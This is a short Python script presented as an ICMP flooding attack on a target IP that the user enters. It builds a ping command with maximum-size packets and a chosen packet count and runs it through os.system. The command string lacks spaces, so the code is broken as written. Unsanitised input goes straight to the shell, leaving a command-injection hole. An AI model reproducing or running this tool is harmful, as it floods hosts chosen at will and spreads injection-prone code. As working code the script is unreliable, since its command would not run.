import os
import sys 
import time

def icmp_startattack():

    hostip = input("enter target ip: ")
  
    ippacketData = input("Enter the size of each of the ip packet: ")
    number = input("Enter the number of packets to sent: ")
    # recommended size 65500 which is max available for ip packet 
    
	
    print("Attacking the target with crafted icmp packets") 
    # execution of the attack in the shell 
    os.system("ping" + hostip + "-l" + ippacketData + "-n" + number)
	
   # os.popen("ping 192.168.43.1 -w 1 -n 2")

icmp_startattack()  # called the main attack execution function 

print("Attack finished")